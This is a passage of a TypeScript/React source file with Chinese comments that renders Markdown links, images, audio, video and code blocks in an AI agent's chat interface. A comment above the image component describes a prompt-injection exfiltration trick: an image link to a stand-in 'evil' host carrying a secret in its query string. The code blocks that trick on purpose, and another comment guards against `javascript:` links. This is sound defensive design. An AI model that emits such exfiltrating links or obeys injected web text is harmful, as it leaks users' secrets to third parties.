  // 同一次（flushSync 的）提交里拿到解析后的文本节点。
  if (on || eager) return <Markdown text={text} />;
  return (
    <div ref={ref} className="md md-lazy">
      {text}
    </div>
  );
});

/**
 * Markdown 链接。
 *
 * 不能把 href 原样丢给 `<a>`：相对路径和空地址会被浏览器解析成
 * `http://localhost:1420/…`（开发时的 Vite 页，打包后是 webview 自己的
 * origin）。点下去不是打开文件，而是把应用导航走 —— 而且没有后退按钮。
 *
 * 本地路径（含模型误写成应用 origin 的假网址）在应用内预览 —— 模型交付
 * 的 docx / PDF 点开就能看，预览窗里有"系统应用打开"兜底；真正的
 * http(s) 走系统浏览器。
 */
function MdLink({
  href,
  children,
  plain = false,
}: {
  href?: string | undefined;
  children?: React.ReactNode;
  /** 只要链接本身：音频读不到时的退路用它，免得又绕回播放器。 */
  plain?: boolean;
}) {
  const { t } = useT();
  const root = useContext(ProjectRootContext);
  const [err, flashErr] = useTimedFlag(false, 2000);
  const label = extractText(children);
  const target = resolveMdLink(href, label, root);

  if (!target) return <>{children}</>;

  // 指向本地音频的链接就地给播放器（模型说「你听一下：[a.mp3](a.mp3)」时，
  // 用户要的是听，不是被拉去外部播放器）。图片语法那条路见 MdImage。
  if (!plain && target.kind === "file") {
    const audio = audioMimeOf(target.value);
    if (audio) {
      return <LocalAudio key={target.value} path={target.value} alt={label} />;
    }
  }

  const onClick = (e: React.MouseEvent<HTMLAnchorElement>) => {
    e.preventDefault();
    if (target.kind === "file") {
      openFilePreview(target.value);
      return;
    }
    if (target.kind === "agent") {
      openSubagent(target.value, label);
      return;
    }
    if (target.kind === "session") {
      if (!openSession(target.value)) flashErr(true);
      return;
    }
    if (target.kind === "reveal") {
      revealInFinder(target.value).catch(() => flashErr(true));
      return;
    }
    // ⌘ / Ctrl 点击：本来要进内置浏览器的网址改走系统浏览器。
    const external = (e.metaKey || e.ctrlKey) && /^https?:/i.test(target.value);
    if (target.kind === "browser" && !external && openInPanelBrowser(target.value)) return;
    openInBrowser(target.value).catch(() => flashErr(true));
  };

  const chip = target.kind === "agent" || target.kind === "session";
  // 带意图的链接前面挂一枚动作图标：点之前就知道是开浏览器还是开文件夹。
  const intentIcon =
    target.kind === "browser" ? <BrowserIcon /> : target.kind === "reveal" ? <FolderIcon /> : null;
  const errText =
    target.kind === "session" ? t("transcript.md.sessionDeleted") : t("transcript.md.cantOpen");

  return (
    <>
      <a
        href={target.href}
        className={
          chip ? `md-agent-link md-${target.kind}-link` : intentIcon ? "md-intent-link" : undefined
        }
        title={err ? errText : target.title}
        onClick={onClick}
      >
        {chip ? (
          <span className="md-agent-icon" aria-hidden>
            {target.kind === "agent" ? <ForkIcon /> : "↶"}
          </span>
        ) : null}
        {intentIcon ? (
          <span className="md-link-icon" aria-hidden>
            {intentIcon}
          </span>
        ) : null}
        {children}
      </a>
      {err ? (
        <span className="md-link-err" role="status">
          {errText}
        </span>
      ) : null}
    </>
  );
}

type MdLinkTarget = {
  /** browser：内置浏览器打开 `value`（网址或 file:// 地址）；reveal：在文件夹中显示 `value`。 */
  kind: "url" | "file" | "agent" | "session" | "browser" | "reveal";
  value: string;
  href: string;
  title: string;
};

/**
 * 把模型写的 href 收成"打开网址"、"打开本地文件"、"打开子 agent 会话"
 * 或"跳到历史会话"。
 */
function resolveMdLink(href: string | undefined, label: string, root: string): MdLinkTarget | null {
  const raw = (href ?? "").trim();

  // `browser:…` / `reveal:…`：模型写明了点击意图（见 lib/linkIntent）。
  // 前缀后面那段按普通链接解析；意图对它不成立时（网址没法"在文件夹
  // 中显示"、`.json` 不该开进浏览器）退回普通链接的默认行为。
  const split = splitLinkIntent(raw);
  if (split) {
    // 前缀后面那段要重新过一遍协议白名单：`keepFileUrls` 是按前缀整段放行
    // 的，不过这一道，`browser:javascript:…` 就带着任意协议进了 href 和
    // openUrl。过不去（清成空串）就当纯文本，不再按链接文字猜路径。
    const rest = keepFileUrls(split.rest);
    if (!rest) return null;
    const inner = resolveMdLink(rest, label, root);
    if (split.intent === "reveal" && inner?.kind === "file") {
      return { ...inner, kind: "reveal" };
    }
    if (split.intent === "browser" && inner?.kind === "url" && /^https?:/i.test(inner.value)) {
      return { ...inner, kind: "browser" };
    }
    if (split.intent === "browser" && inner?.kind === "file" && browserOpenableFile(inner.value)) {
      return { ...inner, kind: "browser", value: fileUrlOf(inner.value) };
    }
    return inner;
  }

  // `agent:agt_xxx`：子 agent 的会话（Task 工具提示词里教模型这么写）。
  if (raw.toLowerCase().startsWith(AGENT_LINK_SCHEME)) {
    const id = raw.slice(AGENT_LINK_SCHEME.length).trim();
    if (!id) return null;
    return {
      kind: "agent",
      value: id,
      href: raw,
      title: t("transcript.md.openSubagent", { id }),
    };
  }

  // `riot://session/ses_xxx`：历史会话（系统提示词 past_sessions 一节）。
  const sessionId = sessionIdFromHref(raw);
  if (sessionId) {
    return { kind: "session", value: sessionId, href: raw, title: t("transcript.md.switchSession") };
  }

  if (raw.startsWith("file://")) {
    const path = fileUrlToPath(raw);
    return path ? fileTarget(path) : null;
  }

  if (/^https?:\/\//i.test(raw)) {
    try {
      const u = new URL(raw);
      if (u.origin === window.location.origin) {
        const rel = decodeURIComponent(u.pathname).replace(/^\/+/, "");
        const name = rel || label.trim();
        if (!name) return null;
        return fileTarget(looksAbsPath(name) ? name : joinRoot(root, name));
      }
      // 本机的开发服务默认开进内置浏览器（⌘ 点击走系统浏览器，见 MdLink）：
      // 回答里给出它，就是要用户看一眼刚起好的页面，不该把人带出窗口。
      if (isLocalDevUrl(u.href)) {
        return {
          kind: "browser",
          value: u.href,
          href: u.href,
          title: t("transcript.md.openLocal", { url: u.href }),
        };
      }
      return { kind: "url", value: u.href, href: u.href, title: u.href };
    } catch {
      return null;
    }
  }

  // Windows 盘符 `D:/…` 长得像"单字母协议 + 冒号"，得先排除 —— 否则当成
  // 网址交给系统 opener，被它的协议白名单拒掉，点了只报"打不开"。
  if (/^[a-z][a-z0-9+.-]*:/i.test(raw) && !looksAbsPath(tryDecodePath(raw))) {
    return { kind: "url", value: raw, href: raw, title: raw };
  }

  // markdown 渲染成 href 时地址被 percent-encode 过（中文、空格都成了
  // %XX）。file:// 分支的 URL 解析自带解码；这条纯路径分支得自己解，
  // 否则中文文件名拼出来的路径永远不存在。链接文字是明文，不用解。
  const pathish = raw ? tryDecodePath(raw) : label.trim();
  if (!pathish || pathish.startsWith("#")) return null;
  return fileTarget(looksAbsPath(pathish) ? pathish : joinRoot(root, pathish));
}

/** 文件名里真有孤立 `%` 时 decodeURIComponent 会抛 —— 那就按原样用。 */
function tryDecodePath(s: string): string {
  try {
    return decodeURIComponent(s);
  } catch {
    return s;
  }
}

function fileTarget(path: string): MdLinkTarget {
  return { kind: "file", value: path, href: toFileHref(path), title: path };
}

function toFileHref(absPath: string): string {
  const unified = absPath.replace(/\\/g, "/");
  if (/^[A-Za-z]:/.test(unified)) return `file:///${unified}`;
  if (unified.startsWith("/")) return `file://${unified}`;
  return `file:///${unified}`;
}

function fileUrlToPath(url: string): string | null {
  try {
    let p = decodeURIComponent(new URL(url).pathname);
    if (/^\/[A-Za-z]:/.test(p)) p = p.slice(1);
    return p || null;
  } catch {
    return null;
  }
}

/**
 * Markdown 图片：`![说明](路径)`。
 *
 * 模型这么写是要把一张图**贴给用户看**，自己并不需要看 —— 系统提示词和
 * Read 的工具提示都教它：只给用户看的图不要 Read（读一张图要花上千
 * token，还会一直留在上下文里），写成图片引用就行。这条路上模型一个
 * token 都不花，图从磁盘直接进界面。
 *
 * 不能把 src 原样交给 `<img>`：webview 不加载 `file://`，纯路径会被解析
 * 成应用 origin 下的地址（和 [`MdLink`] 面对的是同一个问题），结果是一张
 * 裂图。本地路径按 [`resolveMdLink`] 同一套规则收成绝对路径，再经
 * `read_file_bytes` 读进来转 blob URL —— 和文件预览的图片查看同一条路、
 * 同一道预览围栏（见宿主的 preview 模块）。
 *
 * `[约束]` http(s) 的图**不加载**，渲染成一个用系统浏览器打开的链接。
 * 一是 CSP 的 img-src 没放行远程源；二是这正是提示注入借图片外传数据的
 * 经典通道 —— 网页里的一句话让模型写出 `![](https://evil/?q=<密钥>)`，
 * webview 一加载就把数据送出去了。模型要看远程图走 WebFetch，那条路有
 * 准入和授权。
 */
function MdImage({
  src,
  alt,
  title,
}: {
  src?: string | undefined;
  alt?: string | undefined;
  title?: string | undefined;
}) {
  const root = useContext(ProjectRootContext);
  const target = resolveMdLink(src, "", root);
  const label = alt?.trim() ?? "";

  if (!target || target.kind === "agent" || target.kind === "session") {
    return label ? <span className="md-img-broken">{label}</span> : null;
  }
  if (target.kind === "url") {
    return (
      <span className="md-img-remote">
        <MdLink href={target.href}>{label || target.href}</MdLink>
      </span>
    );
  }
  // 音频同理：一条带文件名的播放条。
  const audio = audioMimeOf(target.value);
  if (audio) {
    return <LocalAudio key={target.value} path={target.value} alt={label} />;
  }
  // 视频同一种写法，就地给播放器（照 Claude：做完的视频直接在对话里看）。
  const video = videoMimeOf(target.value);
  if (video) {
    return <LocalVideo key={target.value} path={target.value} alt={label} />;
  }
  // 不是界面认得的图片类型（模型把 pdf / docx 写成了图片引用）就按
  // 文件链接给，点开走预览，好过一张永远加载不出来的图。
  const mime = imageMimeOf(target.value);
  if (!mime) {
    return <MdLink href={target.href}>{label || basename(target.value)}</MdLink>;
  }
  // 按路径 key：换了路径整个重挂，旧 blob 在卸载时释放，不会有一帧
  // 显示着已经 revoke 掉的地址。
  return (
    <LocalImage key={target.value} path={target.value} mime={mime} alt={label} title={title} />
  );
}

/**
 * 刚读进来的本地图片 blob，按「路径 + 类型」短暂共享。
 *
 * 正在流的那条回答落定时，整条从流式区换成历史行 —— 两个不同的 React
 * 实例。不共享的话，图片在那一刻重新读盘：先闪回文件名占位、
 * 高度塌下去，再撑回原图，对话流跟着跳一下。
 *
 * `[约束]` 只在读完后的很短一段时间里共享，过期就重读。模型常常改完
 * 同一个 `chart.png` 再贴一次，按路径长期缓存会给它看旧图。换实例只差
 * 一次提交，几秒足够盖住。
 */
const BLOB_FRESH_MS = 3_000;
const freshBlobs = new Map<string, { url: string; at: number }>();
/** blob URL 的持有数。归零后延迟回收：换实例时旧的先卸、新的后挂。 */
const blobRefs = new Map<string, { n: number; timer: number }>();

function freshBlob(key: string): string | null {
  const hit = freshBlobs.get(key);
  return hit && Date.now() - hit.at < BLOB_FRESH_MS ? hit.url : null;
}

function retainBlob(url: string) {
  const r = blobRefs.get(url);
  if (r) {
    window.clearTimeout(r.timer);
    r.n++;
  } else {
    blobRefs.set(url, { n: 1, timer: 0 });
  }
}

function releaseBlob(url: string) {
  const r = blobRefs.get(url);
  if (!r || --r.n > 0) return;
  window.clearTimeout(r.timer);
  r.timer = window.setTimeout(() => {
    if (r.n > 0) return;
    blobRefs.delete(url);
    for (const [k, v] of freshBlobs) if (v.url === url) freshBlobs.delete(k);
    URL.revokeObjectURL(url);
  }, BLOB_FRESH_MS);
}

/** 本地文件 → blob URL。读不到时 `failed`。 */
function useFileBlob(path: string, mime: string): { src: string | null; failed: boolean } {
  const key = `${mime}\u0000${path}`;
  const [src, setSrc] = useState<string | null>(() => freshBlob(key));
  const [failed, setFailed] = useState(false);

  useEffect(() => {
    const hit = freshBlob(key);
    if (hit) {
      retainBlob(hit);
      setSrc(hit);
      return () => releaseBlob(hit);
    }
    let stale = false;
    let url: string | null = null;
    readFileBytes(path).then(
      (buf) => {
        if (stale) return;
        url = URL.createObjectURL(new Blob([buf], { type: mime }));
        freshBlobs.set(key, { url, at: Date.now() });
        retainBlob(url);
        setSrc(url);
      },
      () => {
        if (!stale) setFailed(true);
      },
    );
    return () => {
      stale = true;
      if (url) releaseBlob(url);
    };
  }, [key, path, mime]);

  return { src, failed };
}

/** 刚领到的播放地址，用处和 freshBlobs 一样：流式那条落定换实例时不闪回占位。 */
const freshMedia = new Map<string, { url: string; at: number }>();

/**
 * 本地音视频 → 播放地址（见 bridge 的 mediaUrl）。领不到时 `failed`。
 * 每次挂载都重新领：文件没变是同一个地址，变了拿到新的。
 */
function useMediaSrc(path: string): { src: string | null; failed: boolean } {
  const [src, setSrc] = useState<string | null>(() => {
    const hit = freshMedia.get(path);
    return hit && Date.now() - hit.at < BLOB_FRESH_MS ? hit.url : null;
  });
  const [failed, setFailed] = useState(false);

  useEffect(() => {
    let stale = false;
    mediaUrl(path).then(
      (url) => {
        freshMedia.set(path, { url, at: Date.now() });
        if (!stale) setSrc(url);
      },
      () => {
        if (!stale) setFailed(true);
      },
    );
    return () => {
      stale = true;
    };
  }, [path]);

  return { src, failed };
}

/** 视频封面按播放地址记：文件没变就不用重挑。封面是 data URL，只留最近这些。 */
const POSTER_KEEP = 24;
const posterCache = new Map<string, Poster | null>();

function keepPoster(src: string, poster: Poster | null) {
  posterCache.set(src, poster);
  for (const k of posterCache.keys()) {
    if (posterCache.size <= POSTER_KEEP) break;
    posterCache.delete(k);
  }
}

/** 磁盘上的一张图：读进来贴出，点击全屏放大（和工具卡片里的截图同一个查看器）。 */
function LocalImage({
  path,
  mime,
  alt,
  title,
}: {
  path: string;
  mime: string;
  alt: string;
  title?: string | undefined;
}) {
  const { t } = useT();
  const { src, failed } = useFileBlob(path, mime);
  const [viewer, setViewer] = useState(false);
  const name = alt || basename(path);

  if (failed) {
    // 读不到（围栏外、超上限、已删除）：留一个能点的文件链接 —— 点开走
    // 预览那条路，预览也读不到时会退到访达定位，用户至少知道图在哪。
    return (
      <span className="md-img-broken">
        <MdLink href={toFileHref(path)}>{name}</MdLink>
        <span className="md-link-err" role="status">
          {t("transcript.md.imageUnavailable")}
        </span>
      </span>
    );
  }
  if (!src) {
    return (
      <span className="md-img-pending" title={path}>
        {name}
      </span>
    );
  }
  return (
    <>
      <button
        type="button"
        className="md-img-wrap"
        onClick={() => setViewer(true)}
        aria-label={t("transcript.image.zoomNamed", { name })}
        title={title ?? path}
      >
        <img className="md-img" src={src} alt={name} />
      </button>
      {viewer ? <ShotViewer src={src} alt={name} onClose={() => setViewer(false)} /> : null}
    </>
  );
}

/**
 * 磁盘上的一段视频：交给原生播放器，边播边读（见 useMediaSrc），多大都行。
 * 桌面和网页版同一条路。读不到时退成文件链接。
 */
function LocalVideo({ path, alt }: { path: string; alt: string }) {
  const { t } = useT();
  const { src, failed } = useMediaSrc(path);
  // undefined = 还在挑封面；null = 挑不出来，用播放器默认的第一帧。
  // 同一个地址挑过的封面直接拿（见 posterCache）。
  const [poster, setPoster] = useState<Poster | null | undefined>(() =>
    src ? posterCache.get(src) : undefined,
  );
  /** 点过播放了：封面层撤掉，换成播放器自己的控件。 */
  const [started, setStarted] = useState(false);
  const name = alt || basename(path);

  useEffect(() => {
    if (!src || posterCache.has(src)) {
      if (src) setPoster(posterCache.get(src));
      return;
    }
    let stale = false;
    void posterOf(src).then((p) => {
      keepPoster(src, p ?? null);
      if (!stale) setPoster(p ?? null);
    });
    return () => {
      stale = true;
    };
  }, [src]);

  if (failed) {
    return (
      <span className="md-img-broken">
        <MdLink href={toFileHref(path)}>{name}</MdLink>
        <span className="md-link-err" role="status">
          {t("transcript.md.videoUnavailable")}
        </span>
      </span>
    );
  }
  // 封面挑好之前不挂播放器，否则先闪一下黑色的第一帧。
  if (!src || poster === undefined) {
    return (
      <span className="md-img-pending" title={path}>
        {name}
      </span>
    );
  }
  return (
    <VideoPlayer
      src={src}
      path={path}
      name={name}
      poster={poster}
      started={started}
      onStart={() => setStarted(true)}
    />
  );
}

/**
 * 视频播放器。控件自己画（为什么不用原生 controls 见 MediaControls）：
 * 叠在画面底部，暂停时常显，播放时指针移上来才出现；点画面切换播放。
 *
 * 封面不用 video 的 poster 属性，而是自己盖一层图：WebKit 带着 poster
 * 时会推迟建视频图层，拖进度条（没点播放）会把 poster 撤掉却画不出那一帧
 * —— 暂停时整块空着。盖层只管「开播之前」，点一下就撤。
 */
function VideoPlayer({
  src,
  path,
  name,
  poster,
  started,
  onStart,
}: {
  src: string;
  path: string;
  name: string;
  poster: Poster | null;
  started: boolean;
  onStart: () => void;
}) {
  const { t } = useT();
  /** 在对话流里占位的外层。全屏时它留在原地、钉住高度（见 useVideoFullscreen）。 */
  const wrapRef = useRef<HTMLSpanElement>(null);
  /** 真正进全屏的那一层：画面 + 控件。 */
  const stageRef = useRef<HTMLSpanElement>(null);
  const videoRef = useRef<HTMLVideoElement>(null);
  const media = useMediaPlayback(videoRef, src);
  /**
   * 暂停那一帧的截图（data URL）。null = 没暂停过 / 正在放。
   *
   * WKWebView 里暂停着的视频，合成图层一旦被丢掉就不再重画：切走会话再
   * 切回（整个对话面板走 content-visibility）、暂停中拖进度条，画面都会
   * 整块变黑。早先的办法是把视频 display:none 一帧逼它重建图层，但切换
   * 会话那条路上没人去触发，而且重建本身也闪一下。截一张图盖上去是普通
   * 图片，任何时候都画得出来；开播就撤掉。
   */
  const [still, setStill] = useState<string | null>(null);
  const { fullscreen, filled, toggle: toggleFullscreen } = useVideoFullscreen(wrapRef, stageRef, videoRef);

  const cover = poster && !started ? poster : null;
  return (
    <span
      ref={wrapRef}
      className="md-video-wrap"
      // 显示宽度给外框（它的百分比相对正文列，解析得出来），视频铺满外框、
      // 按比例算高。宽度挂在视频上的话外框是 fit-content，两边互相依赖，
      // 元数据到之前按默认的 300px 算，先窄后宽地跳一下。
      {...(poster ? { style: videoBoxStyle(poster) } : {})}
      {...(media.playing ? { "data-playing": "" } : {})}
    >
      <span ref={stageRef} className={filled ? "md-video-stage is-filled" : "md-video-stage"}>
        <video
          ref={videoRef}
          className="md-video"
          // 暂停截图要画进 canvas，见 posterOf。写在 src 前面：React 按顺序设。
          crossOrigin="anonymous"
          src={src}
          preload="metadata"
          playsInline
          title={path}
          // 一开始就按封面的比例和最终显示尺寸占位：元数据到之前播放器按
          // 300×150 占位，盖层会先缩成一小块再撑开。
          //
          // `[约束]` 用样式（aspect-ratio + 算好的宽度）而不是 width/height
          // 属性。属性会成为视频的固有尺寸（1920×1080 这种），WebKit 进出
          // 全屏时按它重建视频图层，画面和外框错开一截、看着像重新加载了
          // 一下 —— 没挑出封面（黑场、不写属性）的视频就没这个问题。
          {...(poster ? { style: { width: "100%", height: "auto", aspectRatio: `${poster.w} / ${poster.h}` } } : {})}
          {...media.handlers}
          onClick={media.toggle}
          onPlay={(e) => {
            media.handlers.onPlay(e);
            // 用键盘、画中画之类绕过盖层开播的，盖层也跟着撤。
            onStart();
          }}
          onPause={(e) => {
            media.handlers.onPause(e);
            setStill(stillFrame(e.currentTarget));
          }}
          onSeeked={(e) => {
            if (e.currentTarget.paused) setStill(stillFrame(e.currentTarget));
          }}
        >
          {name}
        </video>
        {/* 暂停画面：截下来的当前帧盖在视频上，开播就撤（见 stillFrame）。 */}
        {still && !media.playing ? (
          <img className="md-video-still" src={still} alt="" draggable={false} />
        ) : null}
        {cover ? (
          <button
            type="button"
            className="md-video-cover"
            aria-label={t("transcript.md.playVideo", { name })}
            title={path}
            // 在点击里直接 play()：用户手势还在，有声播放不会被拦。
            onClick={() => {
              onStart();
              void videoRef.current?.play().catch(() => {});
            }}
          >
            <img src={cover.src} alt="" draggable={false} />
            <span className="md-video-play" aria-hidden>
              <svg viewBox="0 0 24 24" width="22" height="22">
                <path d="M8 5.5v13l10.5-6.5z" fill="currentColor" />
              </svg>
            </span>
          </button>
        ) : (
          <span className="md-video-controls">
            <MediaBar
              media={media}
              enabled
              label={name}
              extra={
                <>
                  <button
                    type="button"
                    className="media-btn"
                    onClick={() => {
                      if (videoRef.current) videoRef.current.muted = !videoRef.current.muted;
                    }}
                    aria-label={media.muted ? t("transcript.md.videoUnmute") : t("transcript.md.videoMute")}
                    title={media.muted ? t("transcript.md.videoUnmute") : t("transcript.md.videoMute")}
                  >
                    <VolumeGlyph muted={media.muted} />
                  </button>
                  <button
                    type="button"
                    className="media-btn"
                    onClick={toggleFullscreen}
                    aria-label={
                      fullscreen ? t("transcript.md.videoExitFullscreen") : t("transcript.md.videoFullscreen")
                    }
                    title={fullscreen ? t("transcript.md.videoExitFullscreen") : t("transcript.md.videoFullscreen")}
                  >
                    <FullscreenGlyph exit={fullscreen} />
                  </button>
                </>
              }
            />
          </span>
        )}
      </span>
    </span>
  );
}

/**
 * 截下视频此刻的画面（暂停时盖在视频上，见 VideoPlayer 的 still）。按显示
 * 需要缩到最宽 1280，JPEG —— 原尺寸 1080p 的 PNG 白占内存。解不出画面
 * （还没解出首帧）返回 null，那就不盖。
 */
function stillFrame(v: HTMLVideoElement): string | null {
  const w = v.videoWidth;
  const h = v.videoHeight;
  if (!w || !h) return null;
  const scale = Math.min(1, 1280 / w);
  const canvas = document.createElement("canvas");
  canvas.width = Math.round(w * scale);
  canvas.height = Math.round(h * scale);
  const ctx = canvas.getContext("2d");
  if (!ctx) return null;
  try {
    ctx.drawImage(v, 0, 0, canvas.width, canvas.height);
    return canvas.toDataURL("image/jpeg", 0.85);
  } catch {
    return null;
  }
}

/** 视频最高这么高（和 styles.css 的 .md-video 一致）。 */
const VIDEO_MAX_H = 480;

/**
 * 按封面量出的原始尺寸给播放器定显示框：比例照原片，宽度不超过原片、
 * 不超过 VIDEO_MAX_H 对应的宽度、不超过容器。
 */
function videoBoxStyle(p: Poster): React.CSSProperties {
  const w = Math.min(p.w, (VIDEO_MAX_H * p.w) / p.h);
  return { width: `min(100%, ${Math.round(w)}px)` };
}

/**
 * 磁盘上的一段音频：文件名 + 原生播放条。
 *
 * 读法和视频一样边播边读；读不到退回文件链接（`plain`，不再绕回这里），点开交给系统播放器。
 */
function LocalAudio({ path, alt }: { path: string; alt: string }) {
  const { t } = useT();
  const { src, failed } = useMediaSrc(path);
  const name = alt || basename(path);

  if (failed) {
    return (
      <span className="md-img-broken">
        <MdLink href={toFileHref(path)} plain>
          {name}
        </MdLink>
        <span className="md-link-err" role="status">
          {t("transcript.md.audioUnavailable")}
        </span>
      </span>
    );
  }
  // 播放条自己画（见 AudioPlayer）：原生 <audio controls> 在 WebKit 里切换
  // 会话时会当场重排。文件还没读进来时画同尺寸的禁用态，不跳。
  return (
    <span className="md-audio" title={path}>
      <span className="md-audio-name">{name}</span>
      <AudioPlayer src={src} label={name} />
    </span>
  );
}

/** 挑出来的封面：图和视频的原始尺寸（给播放器定比例）。 */
type Poster = { src: string; w: number; h: number };

/**
 * 给视频挑一帧当封面。
 *
 * 不设封面时播放器显示第一帧，而片子大多是黑场淡入 —— 一整块黑，
 * 看不出是什么。依次试几个时间点，取第一张不是黑场的；都偏暗就用
 * 最后一张。在一个离屏的 video 上 seek 再画到 canvas，不碰页面上那个。
 * 解不开、跨不过去就返回 undefined，播放器照常用第一帧。
 */
async function posterOf(src: string): Promise<Poster | undefined> {
  const v = document.createElement("video");
  v.muted = true;
  // 桌面的播放地址和界面不同源：不声明就画不进 canvas。要在 src 之前设。
  v.crossOrigin = "anonymous";
  v.preload = "auto";
  v.src = src;
  const once = (ev: string) =>
    new Promise<boolean>((resolve) => {
      const ok = () => resolve(true);
      v.addEventListener(ev, ok, { once: true });
      v.addEventListener("error", () => resolve(false), { once: true });
      window.setTimeout(() => resolve(false), 5000);
    });
  try {
    if (!(await once("loadeddata"))) return undefined;
    const d = Number.isFinite(v.duration) ? v.duration : 0;
    const w = v.videoWidth;
    const h = v.videoHeight;
    if (!w || !h) return undefined;
    // 封面按显示尺寸画就够，原尺寸 1080p 转 JPEG 白占内存。
    const scale = Math.min(1, 960 / w);
    const canvas = document.createElement("canvas");
    canvas.width = Math.round(w * scale);
    canvas.height = Math.round(h * scale);
    const ctx = canvas.getContext("2d", { willReadFrequently: true });
    if (!ctx) return undefined;
    let last: string | undefined;
    for (const t of [Math.min(1, d * 0.1), Math.min(3, d * 0.2), d * 0.5]) {
      v.currentTime = t;
      if (!(await once("seeked"))) break;
      ctx.drawImage(v, 0, 0, canvas.width, canvas.height);
      last = canvas.toDataURL("image/jpeg", 0.85);
      if (brightness(ctx, canvas.width, canvas.height) > 0.08) return { src: last, w, h };
    }
    return last ? { src: last, w, h } : undefined;
  } catch {
    return undefined;
  } finally {
    v.removeAttribute("src");
    v.load();
  }
}

/** 画面平均亮度（0–1），隔点取样。判黑场用，不求精确。 */
function brightness(ctx: CanvasRenderingContext2D, w: number, h: number): number {
  const data = ctx.getImageData(0, 0, w, h).data;
  let sum = 0;
  let n = 0;
  for (let i = 0; i < data.length; i += 4 * 97) {
    sum += 0.2126 * data[i]! + 0.7152 * data[i + 1]! + 0.0722 * data[i + 2]!;
    n++;
  }
  return n ? sum / n / 255 : 0;
}

/** 代码块：语言标签（或代码引用的路径）+ 复制按钮。 */
function CodeBlock({
  node: _node,
  ...props
}: React.HTMLAttributes<HTMLPreElement> & { node?: unknown }) {
  const { t } = useT();
  const [copied, flashCopied] = useTimedFlag<"idle" | "ok" | "fail">("idle", 1500);
  const root = useContext(ProjectRootContext);

  const child = props.children as React.ReactElement<
    { className?: string; children?: React.ReactNode } & Record<string, unknown>
  > | null;
  const lang =
    child?.props?.className
      ?.split(" ")
      .find((c) => c.startsWith("language-"))
      ?.slice("language-".length) ?? "";

  // remarkCodeRefs 把引用信息挂成 data 属性，落在内层 <code> 上
  // （见那个插件的说明）。
  const attrs = child?.props ?? {};
  const str = (k: string) => (typeof attrs[k] === "string" ? attrs[k] : "");
  const refPath = str("data-ref-path");
  const refStart = str("data-ref-start");
  const refEnd = str("data-ref-end");

  const copy = () => {
    const text = extractText(child?.props?.children);
    // 剪贴板在窗口失焦等情况下会拒绝 —— 失败还报"已复制"等于骗人
    navigator.clipboard.writeText(text).then(
      () => flashCopied("ok"),
      () => flashCopied("fail"),
    );
  };

  // 和聊天里其它文件引用一样进应用内预览（openFilePreview 按类型分流），
  // 不直接交给系统默认应用 —— xml 这类在 Windows 上没有关联应用，点一下
  // 弹出系统的"选择应用"框。读不到的错误由预览面板报。
  const openRef = () => {
    // 绝对路径认盘符和 UNC（`D:/…`、`\\server\…`），不能只看 `/` 开头 ——
    // 否则 Windows 上 `D:/…` 被拼到项目根后面，成了不存在的路径。
    const full = looksAbsPath(refPath) || !root ? refPath : joinRoot(root, refPath);
    openFilePreview(full);
  };

  const lines = refStart === refEnd ? `${refStart}` : `${refStart}-${refEnd}`;
  const source = extractText(child?.props?.children);
  const streaming = useContext(MdStreamingContext);
  const runCtl = useCodeRun({
    lang: refPath ? "" : lang,
    source,
    root,
    open: streaming && typeof attrs["data-open"] === "string",
  });
  const sessionId = useContext(SessionIdContext);
  const patchCtl = usePatchApply({
    lang: refPath ? "" : lang,
    source,
    sessionId,
    root,
    open: streaming && typeof attrs["data-open"] === "string",
  });

  if (lang === "mermaid") {
    return <MermaidBlock source={source} />;
  }

  // ```app：就地跑一个应用（内容是应用目录）。见 AppsPage 的 AppInline。
  if (!refPath && lang === "app") {
    return (
      <AppInline target={source} open={streaming && typeof attrs["data-open"] === "string"} sessionId={sessionId} />
    );
  }

  const widget = typeof attrs["data-widget"] === "string";
  if (!refPath && (widget || lang === "svg" || lang === "html")) {
    const open = streaming && typeof attrs["data-open"] === "string";
    return (
      <WidgetBlock
        label={widget ? t("transcript.widget.label") : lang}
        kind={lang === "svg" ? "svg" : "html"}
        source={source}
        // 组件和 SVG 默认画出来；```html 是要抄进文件的网页代码，默认看源码。
        preview={widget || lang === "svg"}
        open={open}
        widget={widget}
        copy={copy}
        copied={copied}
        pre={<pre {...props} />}
      />
    );
  }

  return (
    <div className={refPath ? "codeblock is-ref" : "codeblock"}>
      <div className="codeblock-bar">
        {refPath ? (
          <>
            <button
              type="button"
              className="codeblock-ref"
              // 相对路径以项目根为基准。模型偶尔会写绝对路径，那时直接用。
              onClick={openRef}
              title={t("transcript.md.previewRef", { path: refPath })}
            >
              <span className="codeblock-ref-path">{refPath}</span>
              <span className="codeblock-ref-lines">:{lines}</span>
            </button>
          </>
        ) : (
          <span className="codeblock-lang">{lang}</span>
        )}
        <span className="codeblock-actions">
        {runCtl?.button}
        {patchCtl?.button}
        <button
          type="button"
          className="codeblock-copy"
          title={t("transcript.md.quoteTitle")}
          onClick={() => {
            // 放进输入框（不发送）：用户接着写"这段为什么…"。带上语言和
            // 文件位置，模型知道说的是哪一段。
            const where = refPath ? `${refPath}:${lines}\n` : "";
            const fence = source.includes("```") ? "````" : "```";
            shareRunOutput(`${where}${fence}${lang}\n${source.replace(/\n$/, "")}\n${fence}\n`);
          }}
        >
          {t("transcript.md.quote")}
        </button>
        <button type="button" className="codeblock-copy" onClick={copy}>
          {copied === "ok"
            ? (
                <>
                  <CopiedCheck />
                  {t("common.copied")}
                </>
              )
            : copied === "fail"
              ? t("transcript.md.copyFailed")
              : t("common.copy")}
        </button>
        </span>
      </div>
      <pre {...props} />
      {runCtl?.footer}
      {patchCtl?.footer}
    </div>
  );
}

/**
 * 组件 / SVG / HTML 代码块：标题条上多一个「源码 ↔ 预览」的切换。
 *
 * 还在写的组件（围栏没闭合）不画也不刷源码，给一行占位 —— 几百行 HTML
 * 一路刷下来是噪音，画到一半的组件更没意义。SVG / HTML 在写的时候照常
 * 显示源码（那本来就是它们的默认样子之一），写完再按默认切到预览。
 */
function WidgetBlock({
  label,
  kind,
  source,
  preview,
  open,
  widget,
  copy,
  copied,
  pre,
}: {
  label: string;
  kind: WidgetKind;
  source: string;
  preview: boolean;
  open: boolean;
  widget: boolean;
  copy: () => void;
  copied: "idle" | "ok" | "fail";
  pre: React.ReactNode;
}) {
  const { t } = useT();
  const sessionId = useContext(SessionIdContext);
  /** 用户要看预览（按钮的状态，点了立刻翻）。 */
  const [want, setWant] = useState(preview);
  /** 组件挂过了就一直挂着（切到源码只是藏起来）。 */
  const [kept, setKept] = useState(preview);
  /** 组件已经渲染好、量过高度。 */
  const [ready, setReady] = useState(false);
